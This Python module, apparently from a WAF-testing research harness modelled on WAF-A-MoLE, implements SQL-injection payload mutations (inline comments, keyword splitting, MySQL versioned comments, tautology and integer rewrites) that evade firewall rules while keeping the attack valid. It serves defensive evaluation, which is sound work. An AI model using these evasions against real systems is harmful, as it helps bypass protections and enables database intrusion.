"""
SQL-injection mutations.

Design lesson from WAF-A-MoLE (Demetrio et al.): the way to keep a mutated payload
a VALID attack is to mutate at the SQL *token* level and only ever swap things that
are equivalent in SQL. So several of these operators parse the payload with `sqlparse`
and act on tokens, not raw text. That is what makes them "semantics-preserving":
the database executes the mutated query exactly like the original, while the WAF's
regexes — which expect the textbook spelling — miss it.

Every mutation has signature:  fn(payload: str, rng: random.Random) -> str
"""

from __future__ import annotations

import random
import re

import sqlparse
from sqlparse import tokens as T

# Keywords we may split or recase.
_SQL_KEYWORDS = ["SELECT", "UNION", "FROM", "WHERE", "OR", "AND", "SLEEP", "LIKE"]


def _flatten(payload: str):
    """Tokenize SQL into a flat list of tokens, or None if it won't parse."""
    try:
        parsed = sqlparse.parse(payload)
    except Exception:
        return None
    toks = []
    for stmt in parsed:
        toks.extend(list(stmt.flatten()))
    return toks or None


# --- semantics-preserving operators (token-aware) ------------------------

# symbolic <-> keyword operator equivalents that mean the same thing in SQL
_OP_EQUIV = {
    "OR": ["||"], "||": ["OR"],
    "AND": ["&&"], "&&": ["AND"],
    "=": [" LIKE "], "LIKE": ["="],
    "!=": ["<>"], "<>": ["!="],
}


def operator_swap(payload: str, rng: random.Random) -> str:
    """Swap one operator token for an equivalent:  OR->|| , =->LIKE , !=-><>.

    Token-aware so we never corrupt a string literal that happens to contain 'or'."""
    toks = _flatten(payload)
    if not toks:
        return payload
    idxs = [i for i, t in enumerate(toks)
            if t.value in _OP_EQUIV or t.value.upper() in _OP_EQUIV]
    if not idxs:
        return payload
    i = rng.choice(idxs)
    key = toks[i].value if toks[i].value in _OP_EQUIV else toks[i].value.upper()
    repl = rng.choice(_OP_EQUIV[key])
    return "".join(repl if j == i else t.value for j, t in enumerate(toks))


def random_case(payload: str, rng: random.Random) -> str:
    """Randomly recase SQL KEYWORD tokens only:  SELECT -> sElEcT.

    SQL keywords are case-insensitive, so this is always semantics-preserving.
    (Weak vs. WAFs that lowercase first — a lesson the agent gets to learn.)"""
    toks = _flatten(payload)
    if not toks:
        return payload
    out = []
    for t in toks:
        is_kw = (t.ttype in T.Keyword) or (t.value.upper() in _SQL_KEYWORDS)
        if is_kw:
            out.append("".join(c.swapcase() if rng.random() < 0.5 else c for c in t.value))
        else:
            out.append(t.value)
    return "".join(out)


def logical_invariant(payload: str, rng: random.Random) -> str:
    """Append a redundant clause that doesn't change truth:  1=1 -> 1=1 AND 1=1.

    `AND <true>` / `OR <false>` after a tautology keeps the condition's value but
    adds noise that shifts the payload away from known signatures."""
    m = re.search(r"\b\d+\s*=\s*\d+", payload) or re.search(r"'[^']*'\s*=\s*'[^']*'", payload)
    if not m:
        return payload
    add = rng.choice([" AND 1=1", " AND 'a'='a'", " OR 1=2", " OR 'a'='b'"])
    return payload[:m.end()] + add + payload[m.end():]


def change_tautologies(payload: str, rng: random.Random) -> str:
    """Swap a tautology for a different one:  1=1 -> 8=8  or  'x'='x'.

    Same truth value, different literal text, so signature regexes for `1=1` miss it."""
    alts = ["2=2", "8=8", "'x'='x'", "9>1", "5<7"]
    new = re.sub(r"\b1\s*=\s*1\b", lambda _m: rng.choice(alts), payload, count=1)
    if new != payload:
        return new
    # generalize: N=N -> (N+1)=(N+1)
    return re.sub(r"\b(\d+)\s*=\s*\1\b",
                  lambda m: f"{int(m.group(1)) + 1}={int(m.group(1)) + 1}",
                  payload, count=1)


def swap_int_repr(payload: str, rng: random.Random) -> str:
    """Rewrite an integer in an equivalent form:  1 -> 0x1  or  (SELECT 1).

    MySQL treats `0x1` and `(SELECT 1)` as `1`, but the new spelling dodges rules
    that look for the literal digit."""
    ms = list(re.finditer(r"\b\d+\b", payload))
    if not ms:
        return payload
    m = rng.choice(ms)
    n = int(m.group())
    repl = rng.choice([hex(n), f"(SELECT {n})"])
    return payload[:m.start()] + repl + payload[m.end():]


# --- whitespace / comment tricks -----------------------------------------

def inline_comment_spaces(payload: str, rng: random.Random) -> str:
    """Replace spaces with empty comments:  OR 1=1 -> OR/**/1=1.

    To the DB `/**/` is whitespace; to a regex expecting `\\s` it is not. The single
    most effective trick against naive rules."""
    return payload.replace(" ", "/**/")


def whitespace_swap(payload: str, rng: random.Random) -> str:
    """Replace spaces with an alternative whitespace char the DB still accepts."""
    alt = rng.choice(["\t", "\n", "\r", "\f", "\x0b"])
    return payload.replace(" ", alt)


def comment_split_keywords(payload: str, rng: random.Random) -> str:
    """Inject an empty comment INTO a keyword:  SELECT -> SE/**/LECT.

    Works where the DB strips comments during tokenization; can break on engines
    that don't, so the functionality oracle keeps this honest."""
    for kw in _SQL_KEYWORDS:
        m = re.search(kw, payload, re.IGNORECASE)
        if m and len(kw) > 2:
            mid = m.start() + len(kw) // 2
            return payload[:mid] + "/**/" + payload[mid:]
    return payload


def versioned_comment(payload: str, rng: random.Random) -> str:
    """MySQL versioned comment around a keyword:  SELECT -> /*!50000SELECT*/.

    MySQL EXECUTES code inside `/*! ... */`; many WAF regexes skip comments."""
    pattern = re.compile("|".join(_SQL_KEYWORDS), re.IGNORECASE)
    return pattern.sub(lambda m: f"/*!50000{m.group(0)}*/", payload, count=1)


# --- extended action space (see registry.EXTENDED_MUTATIONS) ---------------

def scientific_notation(payload: str, rng: random.Random) -> str:
    """Rewrite an integer in scientific form:  1 -> 1e0  (equals 1 to the DB).

    Dodges rules that look for the literal digit / `0x` / `(SELECT n)` forms."""
    ms = list(re.finditer(r"\b\d+\b", payload))
    if not ms:
        return payload
    m = rng.choice(ms)
    return payload[:m.start()] + m.group() + "e0" + payload[m.end():]


def comment_split_all_keywords(payload: str, rng: random.Random) -> str:
    """Inject `/**/` inside EVERY SQL keyword (stronger than splitting just one):
    UNION SELECT -> UN/**/ION SE/**/LECT."""
    out = payload
    for kw in _SQL_KEYWORDS:
        if len(kw) > 2:
            out = re.sub(
                kw,
                lambda m: m.group()[: len(m.group()) // 2] + "/**/" + m.group()[len(m.group()) // 2:],
                out, flags=re.IGNORECASE,
            )
    return out
